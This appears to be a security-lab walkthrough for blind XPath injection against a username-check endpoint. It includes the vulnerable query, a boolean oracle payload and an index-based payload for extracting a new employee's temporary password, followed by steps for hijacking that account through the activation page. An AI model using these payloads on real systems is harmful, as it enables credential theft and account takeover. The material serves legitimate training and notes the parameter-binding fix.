# BLIND-02 · Username availability: blind extraction from a JSON check

**Goal:** activate the new starter account `d.kowalczyk` with its temporary password.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0.

1. Sign in as `nina.patel` (a line manager) and open **People → Onboarding → New request**. Type in the username
   field and watch the requests it sends: `GET /onboarding/username-check?username=…` answers
   `{"available": true}` or `{"available": false}`.
2. The check is

   ```text
   boolean(/directory/accounts/account[username='{u}'] | /directory/onboarding/request[username='{u}'])
   ```

   Errors answer `false` ("taken"), so they are not a separate signal.
3. `x' or 'a'='a' or 'a'='b` makes the predicate true for every node: `available: false`. With `'a'='b'` inside
   instead: `available: true`. That is your oracle: `x' or (CONDITION) or 'a'='b`.
4. The onboarding requests live in the same document. The temporary password of the approved request for
   `d.kowalczyk` is `/directory/onboarding/request[username='d.kowalczyk']/temporary-password` (8 characters from
   `abcdefghijkmnpqrstuvwxyz23456789`). Extract it with the index trick, as in BLIND-01:

   ```text
   x' or (string-length(substring-before('abcdefghijkmnpqrstuvwxyz23456789', substring(/directory/onboarding/request[username='d.kowalczyk']/temporary-password,1,1))) < 16) or 'a'='b
   ```

   `available: false` means the condition is true.
5. Open `/onboarding/activate` (no sign-in needed), enter `d.kowalczyk`, the temporary password and a new password.
   The account is activated, you are signed in as Dawid Kowalczyk and the lab is solved. Activation allows 10
   attempts per 5 minutes.
6. The patched build binds `$u`; the same input is only a username that does not exist.
